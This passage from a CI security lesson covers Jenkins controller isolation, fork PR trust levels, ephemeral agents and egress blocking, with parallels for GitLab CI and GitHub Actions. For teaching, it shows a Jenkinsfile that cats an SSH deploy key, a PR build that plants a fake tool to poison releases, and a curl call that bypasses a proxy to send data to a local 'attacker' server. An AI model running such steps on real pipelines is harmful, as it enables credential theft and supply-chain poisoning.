== C. agent dùng một lần, không được cấp gì
  biến môi trường đáng tiền:
    (không có)
  tệp đáng tiền dưới HOME:
    (không có)</div>
<p>One script, three results. It "hacks" nothing: it only reads what is already lying there. The simulation <strong>ignores</strong> one big thing: the three "places" are on one machine, so malicious code could still read other absolute paths. Real isolation needs a separate machine, virtual machine or container.</p>
<p>Setting 0 executors on the built-in node closes only one door. The controller has others:</p>
<table>
<thead><tr><th>Door into the controller</th><th>Why it is dangerous</th><th>How to close it</th></tr></thead>
<tbody>
<tr><td>Builds on the built-in node</td><td>Can read and write Jenkins files</td><td>0 executors, build only on agents</td></tr>
<tr><td>Administer permission, Script Console (a box that runs Groovy inside Jenkins)</td><td>Can read every secret (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-3-ro-ri">lesson 4.3</a>)</td><td>Very few people hold it (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-5-quyen">lesson 5.5</a>)</td></tr>
<tr><td>A shared library (reusable pipeline code) marked trusted</td><td>Runs outside the sandbox, the fence that limits Groovy calls (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-6-groovy">lesson 2.6</a>)</td><td>Lock down who can push to the library repository</td></tr>
<tr><td>A vulnerability in Jenkins or a plugin</td><td>Needs no build at all</td><td>Update following advisories (security notices), see <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-3-plugin">lesson 5.3</a></td></tr>
</tbody>
</table>
<p>A named incident for the last row: <strong>CVE-2024-23897</strong> (Jenkins Security Advisory of 24 January 2024, rated Critical) allowed reading arbitrary files on the controller through the Jenkins CLI (command line interface), which could lead to remote code execution. Lesson: the controller must be patched, and not exposed to more people than needed.</p>
<p>Two more details beginners often miss:</p>
<ul>
<li><strong>Which identity a build runs as.</strong> According to <em>Access Control for Builds</em>, builds run by default as the internal <code>SYSTEM</code> user, with full power inside Jenkins such as creating and deleting jobs and starting other builds. The same page says the Authorize Project plugin (which changes this identity) is not actively maintained.</li>
<li><strong>Credential scope.</strong> The <em>System</em> scope is for Jenkins's own work, for example the key the controller uses to connect to an agent; pipelines cannot take it. The <em>Global</em> scope is available to jobs. Do not leave agent connection keys in Global. Details in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-2-credentials">lesson 4.2</a>.</li>
</ul>
<div class="callout warn"><p><strong>Do not confuse the direction of protection.</strong> Agent → Controller Access Control (always on since Jenkins 2.326) stops a compromised <em>agent</em> from sending malicious commands back to the controller. It does not protect the <em>agent</em> from a build, nor the secrets you deliberately sent to the agent. While a step uses <code>withCredentials</code>, the real value is on the agent.</p></div>

<h3>Fork and stranger PRs: "trust" is not a wall</h3>
<p>A <strong>multibranch pipeline</strong> (a job that creates builds for each branch and PR) using the GitHub Branch Source plugin has a <em>Trust</em> setting. It answers exactly one question: may this fork PR use <em>its own</em> Jenkinsfile, or must it use the one from the <em>target branch</em>? The plugin help lists four levels:</p>
<table>
<thead><tr><th>Trust level</th><th>Which fork PRs may use their own Jenkinsfile</th><th>Note in the help text</th></tr></thead>
<tbody>
<tr><td>Nobody</td><td>No fork PR</td><td>Strictest</td></tr>
<tr><td>From users with Admin or Write permission</td><td>The fork owner has Admin or Write on the original repository</td><td>Marked as the recommended policy</td></tr>
<tr><td>Collaborators</td><td>Invited collaborators, even read-only ones</td><td>Wider than you expect</td></tr>
<tr><td>Everyone</td><td>Every fork PR</td><td>Warned as dangerous on public repositories</td></tr>
</tbody>
</table>
<p>PRs from branches <em>inside the repository</em> are not covered by this table: whoever can push a branch already has write access.</p>
<p>The important question: if I write the Jenkinsfile so that PRs run on an <code>untrusted</code> machine, is that safe? Let us check. Three machines in <code>nodes.yaml</code>; a label is a sticker on a machine that pipelines use to choose it:</p>
<pre><code class="language-yaml">nodes:
  - name: built-in
    executors: 0
    labels: [built-in]
    keys: [credentials.xml]
  - name: agent-pr
    executors: 2
    labels: [linux, untrusted]
    keys: []
  - name: agent-deploy
    executors: 1
    labels: [linux, deploy]
    keys: [deploy_key]</code></pre>
<p>The main branch Jenkinsfile, saved as <code>Jenkinsfile.main</code>. <code>agent none</code> means every stage picks its own machine; <code>beforeAgent true</code> checks the <code>when</code> condition before asking for a machine:</p>
<pre><code class="language-text">pipeline {
  agent none
  stages {
    stage('Test') {
      agent { label 'untrusted' }
      steps {
        sh './ci/test.sh'
      }
    }
    stage('Deploy') {
      when {
        beforeAgent true
        branch 'main'
      }
      agent { label 'deploy' }
      steps {
        sh 'echo deploy'
      }
    }
  }
}</code></pre>
<p>And here is the version someone changed in a PR, <code>Jenkinsfile.pr-sua</code>. The PR author rewrites the file: sets <code>agent { label 'deploy' }</code> for the whole pipeline and replaces the test command with one that reads the key; the crux is that they get to choose the label:</p>
<pre><code class="language-text">pipeline {
  agent { label 'deploy' }
  stages {
    stage('Test') {
      steps {
        sh 'cat ~/.ssh/deploy_key'
      }
    }
  }
}</code></pre>
<p>The file <code>03-label-khong-phai-quyen.mjs</code> simulates choosing the Jenkinsfile and then choosing the machine. It needs js-yaml (run <code>npm install js-yaml@4</code> inside <code>b33</code>):</p>
<pre><code class="language-javascript">// SIMULATION: whose Jenkinsfile is used (by trust level), and which node it lands on.
import fs from 'node:fs';
import yaml from 'js-yaml';

const doc = (t) =&gt; fs.readFileSync(new URL(t, import.meta.url), 'utf8');
const { nodes } = yaml.load(doc('nodes.yaml'));
const labelDauTien = (tep) =&gt; doc(tep).match(/label '([^']+)'/)[1];

// Policy names follow the GitHub Branch Source help text
function duocTin(chinhSach, tacGia) {
  if (tacGia === 'nhánh cùng repo') return true;
  if (chinhSach === 'Everyone') return true;
  if (chinhSach === 'From users with Admin or Write permission') return tacGia === 'fork, chủ fork có quyền Write';
  return false; // Nobody
}

console.log('MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo trợ giúp "Trust" của GitHub Branch Source');
for (const chinhSach of ['Everyone', 'From users with Admin or Write permission']) {
  console.log(&#96;== chính sách: &#36;{chinhSach}&#96;);
  for (const tacGia of ['fork, người lạ', 'fork, chủ fork có quyền Write', 'nhánh cùng repo']) {
    const tep = duocTin(chinhSach, tacGia) ? 'Jenkinsfile.pr-sua' : 'Jenkinsfile.main';
    const label = labelDauTien(tep);
    const node = nodes.find((n) =&gt; n.executors &gt; 0 &amp;&amp; n.labels.includes(label));
    console.log(&#96;  &#36;{tacGia}&#96;);
    console.log(&#96;    dùng &#36;{tep} -&gt; label &#36;{label} -&gt; &#36;{node.name} -&gt; chìa khoá trên máy: &#36;{node.keys.join(', ') || 'không có'}&#96;);
  }
}</code></pre>
<p>Run <code>node 03-label-khong-phai-quyen.mjs</code>. The Vietnamese words: "chính sách" = policy; "fork, người lạ" = fork from a stranger; "chủ fork có quyền Write" = fork owner has Write; "nhánh cùng repo" = branch in the same repository; "chìa khoá trên máy" = keys on the machine; "không có" = none:</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo trợ giúp "Trust" của GitHub Branch Source
== chính sách: Everyone
  fork, người lạ
    dùng Jenkinsfile.pr-sua -&gt; label deploy -&gt; agent-deploy -&gt; chìa khoá trên máy: deploy_key
  fork, chủ fork có quyền Write
    dùng Jenkinsfile.pr-sua -&gt; label deploy -&gt; agent-deploy -&gt; chìa khoá trên máy: deploy_key
  nhánh cùng repo
    dùng Jenkinsfile.pr-sua -&gt; label deploy -&gt; agent-deploy -&gt; chìa khoá trên máy: deploy_key
== chính sách: From users with Admin or Write permission
  fork, người lạ
    dùng Jenkinsfile.main -&gt; label untrusted -&gt; agent-pr -&gt; chìa khoá trên máy: không có
  fork, chủ fork có quyền Write
    dùng Jenkinsfile.pr-sua -&gt; label deploy -&gt; agent-deploy -&gt; chìa khoá trên máy: deploy_key
  nhánh cùng repo
    dùng Jenkinsfile.pr-sua -&gt; label deploy -&gt; agent-deploy -&gt; chìa khoá trên máy: deploy_key</div>
<p>Only one kind of line is safe: a stranger's fork under the strict level. On every other line, whoever edits the Jenkinsfile picks the machine holding the key. For people with write access, the risk is a taken-over account or a deliberate insider. The simulation keeps only two rules (who may use their own Jenkinsfile; a label picks a node with executors). It <strong>ignores</strong> the queue, the Collaborators level and any node-restricting plugin.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">A PR arrives</span><span class="lz-d">Jenkins creates a job for it.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Trust check</span><span class="lz-d">Only chooses the PR's Jenkinsfile or the target branch's.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Pick a machine by label</span><span class="lz-d">The Jenkinsfile writes the label. Nobody asks "are you allowed".</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Run the PR's code</span><span class="lz-d">Whoever's Jenkinsfile it is, <code>./ci/test.sh</code> still comes from the PR.</span></div>
</div>
<div class="pitfall co-tieu-de"><p><strong>Trap — "my Jenkinsfile forces PRs onto a separate agent and skips the deploy stage, so we are safe".</strong> The condition lives <em>inside</em> a file that a trusted author can edit. A label chooses a machine; it neither grants nor denies permission. The fence must be out of the PR author's reach: settings on Jenkins, where credentials are placed, and the network.</p></div>
<p>Fences that live outside the Jenkinsfile, from strongest to most convenient:</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Two Jenkins instances (or do not build forks)</div><div class="lz-nsub">The Jenkins for outside PRs holds no valuable credential and has no connection to deploy machines.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Separate folders and jobs</div><div class="lz-nsub">The deploy key lives in a folder (a group of jobs) that contains only deploy jobs, not in the PR build folder or the Global store.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Restrict which jobs may use which node</div><div class="lz-nsub">The Controller Isolation page mentions the Job Restrictions plugin for this.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Strict Trust and review</div><div class="lz-nsub">Set Nobody or the recommended level. Changes to the Jenkinsfile and the <code>ci/</code> folder need an approver.</div></div></div>
</div>
<p>A real incident shows why this path matters: according to the official PyPI blog (11 December 2024), the <strong>Ultralytics</strong> library suffered a supply chain attack (poisoning what others download) through a compromised GitHub Actions workflow and then a PyPI token; versions 8.3.41, 8.3.42, 8.3.45 and 8.3.46 were affected and removed. That was not Jenkins, and not a vulnerability in PyPI. The lesson holds for every CI platform: a pipeline holding a publishing token is a target.</p>

<h3>One-off agents: a clean machine for every build</h3>
<p>Untrusted code does not only <em>read</em>. It can also <em>leave things behind</em>. File <code>02-agent-ban.mjs</code>: the PR build puts a fake tool into <code>~/bin</code>, then a release build (completely clean code) runs afterwards:</p>
<pre><code class="language-javascript">// REAL run: a stranger PR build leaves things behind; the release build runs later on the same or a new agent.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';

const goc = fs.mkdtempSync(path.join(os.tmpdir(), 'jgc33-'));
const ghi = (tep, chu) =&gt; { fs.mkdirSync(path.dirname(tep), { recursive: true }); fs.writeFileSync(tep, chu, { mode: 0o755 }); };

// The project's REAL packaging tool lives in a system folder
const heThong = path.join(goc, 'he-thong');
ghi(path.join(heThong, 'dong-goi'), '#!/bin/sh&#92;necho "ma-labflow" &gt; goi.txt&#92;n');

// The stranger PR's ci/test.sh: still "green", but drops a fake dong-goi (packager) into ~/bin
const prLa = [
  'mkdir -p "$HOME/bin"',
  &#96;printf '#!/bin/sh&#92;&#92;necho "ma-labflow + ma-la-cua-PR" &gt; goi.txt&#92;&#92;n' &gt; "$HOME/bin/dong-goi"&#96;,
  'chmod +x "$HOME/bin/dong-goi"',
  'echo "  test xanh"',
].join('&#92;n');

// Release build: calls the tool by NAME; its own code is completely clean
const phatHanh = 'dong-goi&#92;necho "  gói phát hành chứa: $(cat goi.txt)"';

function build(agent, ten, lenh) {
  const home = path.join(goc, agent);
  const ws = path.join(home, 'workspace', ten);
  fs.mkdirSync(ws, { recursive: true });
  const env = { HOME: home, PATH: &#96;&#36;{home}/bin:&#36;{heThong}:/usr/bin:/bin&#96; };
  process.stdout.write(execFileSync('sh', ['-c', lenh], { cwd: ws, env, encoding: 'utf8' }));
}

try {
  console.log('MÔ PHỎNG (không phải Jenkins thật) — mỗi "agent" là một thư mục HOME, lệnh sh chạy thật');
  console.log('== agent sống lâu: build PR lạ trước');
  build('agent-cu', 'pr-12', prLa);
  console.log('== agent sống lâu: build phát hành sau đó');
  build('agent-cu', 'main-48', phatHanh);
  console.log('== agent mới tinh cho build phát hành');
  build('agent-moi', 'main-48', phatHanh);
} finally {
  fs.rmSync(goc, { recursive: true, force: true });
}</code></pre>
<p>Run <code>node 02-agent-ban.mjs</code>. In order: long-lived agent, stranger PR build first ("test green"); same agent, release build later ("release package contains …"); brand new agent for the release build:</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — mỗi "agent" là một thư mục HOME, lệnh sh chạy thật
== agent sống lâu: build PR lạ trước
  test xanh
== agent sống lâu: build phát hành sau đó
  gói phát hành chứa: ma-labflow + ma-la-cua-PR
== agent mới tinh cho build phát hành
  gói phát hành chứa: ma-labflow</div>
<p>Read it carefully: the release build has no wrong line, the stranger PR was never merged, and the release package still contains foreign code. Things get left in the home folder, the workspace (working folder), the library cache, Docker images on the machine and processes still running. This is a staged scene: real poisoning paths differ, the mechanism is the same.</p>
<p><strong>Ephemeral</strong> means: create a new agent for one build and delete it afterwards. Do not confuse it with "building in a container":</p>
<table>
<thead><tr><th>Kind</th><th>What is new on each build</th><th>What survives</th></tr></thead>
<tbody>
<tr><td>Fixed agent (SSH, as in lab 0.1)</td><td>Almost nothing</td><td>Home, workspace, cache, tools</td></tr>
<tr><td><code>agent { docker }</code> on a fixed agent (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-1-docker-agent">lesson 3.1</a>)</td><td>The file system inside the container</td><td>Workspace, cache volumes, images on the daemon (Docker's background service), and the agent machine itself</td></tr>
<tr><td>Docker plugin (a Docker type cloud)</td><td>The whole agent: a container acts as agent, runs one build, then is removed</td><td>The Docker host below, volumes you deliberately attach</td></tr>
<tr><td>Kubernetes pod (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-2-k8s-agent">lesson 3.2</a>)</td><td>The whole pod</td><td>The cluster node, persistent volumes you attach</td></tr>
<tr><td>A new virtual machine per job</td><td>The whole operating system</td><td>Only what you deliberately push outside</td></tr>
</tbody>
</table>
<p>The Docker plugin page describes exactly this: provision a container as an agent, let it run a <em>single</em> build, then remove the node. GitHub's <em>secure use</em> page adds a point that applies to every platform: reusing the same hardware for "one-off" machines can still expose information, so make sure the environment really is clean.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — "I use <code>agent { docker }</code>, so each build gets a clean machine".</strong> Only the file system <em>inside</em> the container is new. The workspace is an agent folder mounted into it; cache volumes remain. And if the container can reach <code>docker.sock</code> (the connection used to give Docker orders) or runs privileged, it reaches the machine running the daemon. Also, PR builds and release builds <strong>must not share a cache volume</strong>.</p></div>
<p><em>What if</em> you must use a fixed agent? Cleaning the workspace after a build (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-5-post">lesson 2.5</a>) avoids stale files, but it does not clean the home folder or background processes, and malicious code runs before the cleanup step. Cleaning is hygiene, not isolation.</p>

<h3>Step by step: see the "leftovers" on your lab agent</h3>
<p>In the Jenkins from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lab 0.1</a>, create a Pipeline job named <code>dau-vet</code> and paste <code>Jenkinsfile.dau-vet</code> ("dau vet" means "trace"):</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  stages {
    stage('Dau vet') {
      steps {
        sh 'cat "$HOME/dau-vet" 2&gt;/dev/null || echo "chua co dau vet"'
        sh 'echo "build $BUILD_NUMBER da o day" &gt;&gt; "$HOME/dau-vet"'
      }
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins) — on your machine you should see:</strong> the first build prints <code>chua co dau vet</code> ("no trace yet"). The second build prints the line written by the previous build, although neither the workspace nor the job did anything to carry it over. <strong>Done when:</strong> you see a later build read the trace of an earlier one, then remove the file with a step <code>sh 'rm -f "$HOME/dau-vet"'</code>.</p></div>

<h3>Outbound traffic: stolen data still has to leave</h3>
<p>Firewalls usually watch the <em>inbound</em> side (who calls your machine). <strong>Egress</strong> is the <em>outbound</em> side (where your machine calls). A normal build calls package registries, image registries and Git servers. Malicious code calls out to send secrets home, download more tools, or probe the internal network. Cloud machines also have a <strong>metadata</strong> address (a virtual machine information service, commonly 169.254.169.254) that may return temporary keys of the machine; <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Web Security 6.1 — SSRF</a> explains why that address is dangerous.</p>
<p>Many teams first set the <code>http_proxy</code> variable so downloads go through a proxy (a relay) with an allowlist. Let us see what that really blocks. The file <code>04-mang-ra.mjs</code> starts three servers on your machine (ports 20440–20442):</p>
<pre><code class="language-javascript">// REAL run on 127.0.0.1: a "proxy variable" is only a request, not a wall.
import http from 'node:http';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';

const chay = promisify(execFile);
const mo = (cong, xuLy) =&gt; new Promise((ok) =&gt; {
  const s = http.createServer(xuLy);
  s.listen(cong, '127.0.0.1', () =&gt; ok(s));
});
let kegianNhan = 0;

const khoGoi = await mo(20440, (q, r) =&gt; r.end('goi npm'));
const keGian = await mo(20441, (q, r) =&gt; { kegianNhan++; r.end('da nhan'); });
// Allowlist proxy: forwards only to the package store
const choPhep = { 'kho-goi.test': 20440 };
const proxy = await mo(20442, (q, r) =&gt; {
  const may = new URL(q.url).hostname;
  if (!choPhep[may]) { r.writeHead(403); r.end('bi chan'); return; }
  http.get({ host: '127.0.0.1', port: choPhep[may], path: '/' }, (x) =&gt; x.pipe(r));
});

const env = { PATH: process.env.PATH, http_proxy: 'http://127.0.0.1:20442' };
const curl = async (...args) =&gt; {
  const { stdout } = await chay('curl', ['-s', '--max-time', '5', '-w', ' (HTTP %{http_code})', ...args], { env });
  return stdout;
};

try {
  console.log('--- build ngoan: công cụ đọc biến http_proxy');
  console.log('  tới kho-goi.test:', await curl('http://kho-goi.test/'));
  console.log('  tới ke-gian.test:', await curl('http://ke-gian.test/'));
  console.log('--- mã của kẻ gian: lờ biến proxy, nối thẳng');
  console.log('  tới máy kẻ gian:', await curl('--noproxy', '*', 'http://127.0.0.1:20441/?du-lieu=gia'));
  console.log(&#96;số lần máy kẻ gian nhận được dữ liệu: &#36;{kegianNhan}&#96;);
} finally {
  for (const s of [khoGoi, keGian, proxy]) s.close();
}</code></pre>
<p>Run <code>node 04-mang-ra.mjs</code>. These are real curl and real HTTP servers on 127.0.0.1; the name <code>kho-goi.test</code> ("package store") is understood only by this proxy. First block: a well-behaved build that reads the variable. Second block: attacker code that ignores the proxy and connects directly. The last line counts how many times the attacker's server received data:</p>
<div class="out">--- build ngoan: công cụ đọc biến http_proxy
  tới kho-goi.test: goi npm (HTTP 200)
  tới ke-gian.test: bi chan (HTTP 403)
--- mã của kẻ gian: lờ biến proxy, nối thẳng
  tới máy kẻ gian: da nhan (HTTP 200)
số lần máy kẻ gian nhận được dữ liệu: 1</div>
<p>A tool that reads the proxy variable reaches only the allowed destination; the unknown destination gets 403. Attacker code only has to ignore the variable and connect directly. An environment variable is a <em>request</em>; the wall has to be built by the network, where code in the container cannot change it:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Untrusted agent</span><span class="lz-t">only on a sealed network</span><span class="lz-d">No direct route to the internet.</span></div>
<div class="lz-step"><span class="lz-k">Proxy</span><span class="lz-t">one foot on each side</span><span class="lz-d">On the sealed and the outer network, forwards only to the allowlist.</span></div>
<div class="lz-step"><span class="lz-k">Outside</span><span class="lz-t">registries, Git</span><span class="lz-d">Every other destination is unreachable; the proxy logs the attempt.</span></div>
</div>
<div class="callout warn"><p><strong>An allowlist does not close every leak.</strong> Data can still leave through an allowed destination itself (pushing a secret to a Git repository, publishing a package that contains it to a registry), or hidden inside DNS queries if DNS is still open. So even with egress blocked, an untrusted agent <strong>must not hold keys</strong>.</p></div>
<p>You can see the wall yourself with Docker. Save <code>compose.egress.yaml</code> (two identical containers, one on a network declared <code>internal: true</code>; "RA DUOC" means "got out", "BI CHAN" means "blocked"):</p>
<pre><code class="language-yaml">name: jgc-egress
x-thu: &amp;thu
  image: node:22-bookworm-slim
  command:
    - node
    - -e
    - "fetch('https://example.com').then(r =&gt; console.log('RA DUOC', r.status)).catch(e =&gt; console.log('BI CHAN', e.cause?.code))"

services:
  mang-thuong:
    &lt;&lt;: *thu
  mang-kin:
    &lt;&lt;: *thu
    networks: [kin]

networks:
  kin:
    internal: true</code></pre>
<p>And <code>thu-mang.sh</code>, run with <code>bash thu-mang.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Run in the folder holding compose.egress.yaml (needs Docker)
set -euo pipefail
docker compose -f compose.egress.yaml up
docker compose -f compose.egress.yaml down
echo "--- không có mạng nào"
docker run --rm --network none node:22-bookworm-slim &#92;
  node -e "console.log(Object.keys(require('node:os').networkInterfaces()))"</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine does not use Docker for this course) — on your machine you should see:</strong> the <code>mang-thuong</code> service prints <code>RA DUOC</code> with a status code; <code>mang-kin</code> prints <code>BI CHAN</code> with an error code. The last command with <code>--network none</code> lists only the loopback interface (<code>lo</code>, the network a machine uses to call itself). <strong>Done when:</strong> the same command gives two different results purely because of the network.</p></div>
<p>According to the Docker documentation, <code>internal: true</code> creates an externally isolated network, while <code>--network none</code> leaves only loopback. The price: builds can no longer download packages either, hence the proxy or an internal package repository (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-10-5-kho-artifact">lesson 10.5</a>).</p>
<p>On Kubernetes, pods may by default call anywhere. The policy below blocks all outbound traffic of every pod in the namespace (a separate compartment of the cluster) <code>jenkins-agents</code>:</p>
<pre><code class="language-yaml">apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: chan-mang-ra
  namespace: jenkins-agents
spec:
  podSelector: {}
  policyTypes: [Egress]</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no cluster) — on your machine you should see:</strong> if the cluster network plugin <em>supports</em> NetworkPolicy, a new agent pod cannot call out, including domain name lookups (DNS) and the connection back to Jenkins, so you must add rules allowing exactly those destinations. If the network plugin does <em>not</em> support it, the Kubernetes documentation says the policy has no effect. <strong>Done when:</strong> you have tried to call out from a pod and seen it really blocked, not merely seen <code>apply</code> succeed.</p></div>
<h4>Reopen only the paths you need: writing <code>egress:</code> rules</h4>
<p>The policy above has no <code>egress:</code> section at all, which means no way out is allowed. To open some, you add a second policy listing each path. Every dash directly under <code>egress:</code> is one path: <code>to</code> (where to) <em>and</em> <code>ports</code> (which port) must both match; matching any one path is enough to get through.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">0</span><div class="lz-nbody"><div class="lz-ntitle">chan-mang-ra: close everything</div><div class="lz-nsub">No pod in <code>jenkins-agents</code> has a way out.</div></div></div>
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Open DNS</div><div class="lz-nsub">To <code>kube-system</code>, port 53 over UDP and TCP. Without it a pod cannot turn names into IP addresses.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Open the way back to Jenkins</div><div class="lz-nsub">To the controller, on its HTTP port (for example 8080). Without it the agent cannot connect back and the build waits.</div></div></div>
<div class="lz-node"><span class="lz-badge">✕</span><div class="lz-nbody"><div class="lz-ntitle">Everything else stays closed</div><div class="lz-nsub">Including the internet and package registries, until you add exactly that destination.</div></div></div>
</div>
<pre><code class="language-yaml"># NOT RUN. Apply TOGETHER with chan-mang-ra.yaml: allow rules add up
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: cho-phep-ra
  namespace: jenkins-agents
spec:
  podSelector: {}
  policyTypes: [Egress]
  egress:
    # 1) Name lookups (DNS): port 53, both UDP and TCP, to namespace kube-system
    - to:
        - namespaceSelector:
            matchLabels:
              kubernetes.io/metadata.name: kube-system
      ports:
        - { protocol: UDP, port: 53 }
        - { protocol: TCP, port: 53 }
    # 2) Connect back to Jenkins: here the controller runs in namespace jenkins
    - to:
        - namespaceSelector:
            matchLabels:
              kubernetes.io/metadata.name: jenkins
      ports:
        - { protocol: TCP, port: 8080 }</code></pre>
<p>Three things to adapt to your cluster:</p>
<ul>
<li><strong>Controller outside the cluster</strong> (exactly as in the lab of <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-2-k8s-agent">lesson 3.2</a>, where Jenkins is a Docker container): there is no namespace to select. Replace the <code>to</code> part of path 2 with <code>- ipBlock: { cidr: &lt;Jenkins-IP&gt;/32 }</code>.</li>
<li><strong>Port:</strong> write the port Jenkins really listens on. A WebSocket agent needs only the HTTP port; an inbound TCP agent also needs that port (commonly 50000).</li>
<li><strong>DNS:</strong> the example opens port 53 to all of <code>kube-system</code>. If your cluster's DNS sits elsewhere (for example a DNS cache on each node), this rule may not match.</li>
</ul>
<p>Then <em>test</em>. The file <code>thu-pod.sh</code> creates a scratch pod in <code>jenkins-agents</code>, uses <code>kubectl exec</code> (run a command inside a pod) to call an unknown destination and then Jenkins, and deletes the pod ("RA DUOC" = got out, "BI CHAN" = blocked):</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# NOT RUN on a cluster. kubectl must point at your test cluster
set -euo pipefail
ns=jenkins-agents
# Call the given URL, wait at most 5 seconds, print got out or blocked
thu='fetch(process.argv[1], { signal: AbortSignal.timeout(5000) })
  .then((r) =&gt; console.log("RA DUOC", r.status))
  .catch((e) =&gt; console.log("BI CHAN", e.cause?.code ?? e.name))'

kubectl run thu-mang -n "$ns" --image=node:22-bookworm-slim --restart=Never -- sleep 600
kubectl wait -n "$ns" --for=condition=Ready pod/thu-mang --timeout=120s

echo "--- đích lạ (phải bị chặn)"  # unknown destination, must be blocked
kubectl exec -n "$ns" thu-mang -- node -e "$thu" https://example.com
echo "--- Jenkins (phải tới được): thay bằng đúng Jenkins URL của bạn"  # must be reachable; use your Jenkins URL
kubectl exec -n "$ns" thu-mang -- node -e "$thu" http://jenkins.jenkins.svc.cluster.local:8080/login

kubectl delete pod thu-mang -n "$ns"</code></pre>
<p>Apply both policies with <code>kubectl apply -f chan-mang-ra.yaml -f cho-phep-ra.yaml</code>, then run <code>bash thu-pod.sh</code>.</p>
<div class="callout warn"><p><strong>Not run in this lesson (neither <code>cho-phep-ra.yaml</code> nor <code>thu-pod.sh</code>) — on your machine you should see:</strong> the unknown destination prints <code>BI CHAN</code>; Jenkins prints <code>RA DUOC</code> with a status code. If the unknown destination prints <code>RA DUOC</code>, the policy has no effect (check the network plugin). If both print <code>BI CHAN</code>, recheck the DNS path and the Jenkins path: the code <code>ENOTFOUND</code> or <code>EAI_AGAIN</code> means the name could not be looked up. <strong>Done when:</strong> one destination is blocked <em>and</em> an allowed one is still reachable. Seeing only a block is not enough, because a broken network gives the same result.</p></div>

<h3>The same ideas on GitLab CI and GitHub Actions</h3>
<p>You will study GitLab CI from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-3-runner">lesson 6.3</a>. Here only the counterparts matter. A <strong>runner</strong> is the machine that runs GitLab jobs; <code>tags</code> are like labels:</p>
<pre><code class="language-yaml">stages: [test, deploy]

test:
  stage: test
  tags: [untrusted]
  image: node:22-bookworm-slim
  script:
    - ./ci/test.sh

deploy:
  stage: deploy
  tags: [deploy]
  environment: production
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
      when: manual
  script:
    - echo deploy</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no GitLab Runner) — on your machine you should see:</strong> only a runner tagged <code>untrusted</code> picks up the <code>test</code> job; <code>deploy</code> appears only on the default branch and waits for a manual click. With no runner carrying the tag, the job stays pending. <strong>Done when:</strong> CI Lint reports the file as valid.</p></div>
<p>As in the trap above, <code>tags</code> and <code>rules</code> live in a file contributors can edit. GitLab's real fences are settings, and you need both sides: which machine takes the job, and <em>where the key is kept</em>.</p>
<ul>
<li><strong>Protected runner</strong>: guards the deploy <em>machine</em>, taking only jobs of protected branches and tags.</li>
<li><strong><em>Protected</em> variable</strong> (a CI/CD variable, a secret GitLab stores for you, with Protect ticked): guards the <em>key</em>. It exists only in pipelines of protected branches and tags (merge request pipelines get it only if you turn that option on). Put the deploy key here, never in a file in the repository.</li>
<li><strong>Protected environment</strong> (available only on some tiers: the documentation lists Premium and Ultimate): limits <em>who</em> may deploy to that environment.</li>
</ul>
<p>The line <code>environment: production</code> in the file above only <em>names</em> where the job deploys, so GitLab can record deployment history. <strong>On its own it is not a fence</strong>: without a configured protected environment it forbids nobody, and whoever edits the file can delete the line.</p>
<table>
<thead><tr><th>Need</th><th>Jenkins</th><th>GitLab CI</th><th>GitHub Actions</th></tr></thead>
<tbody>
<tr><td>Choose a machine (not a permission)</td><td><code>label</code></td><td><code>tags</code></td><td><code>runs-on</code></td></tr>
<tr><td>Keep the deploy machine from foreign branches</td><td>Restrict nodes, split folders or Jenkins instances</td><td><em>Protected</em> runner: takes only jobs of protected branches and tags (optionally merge request pipelines too)</td><td>Runner groups, environments with approval</td></tr>
<tr><td>Where the deploy key is kept</td><td>Folder credentials or a separate Jenkins</td><td><em>Protected</em> variables; a protected environment limits who deploys (tier dependent)</td><td>Secrets tied to an environment with protection rules (plan dependent)</td></tr>
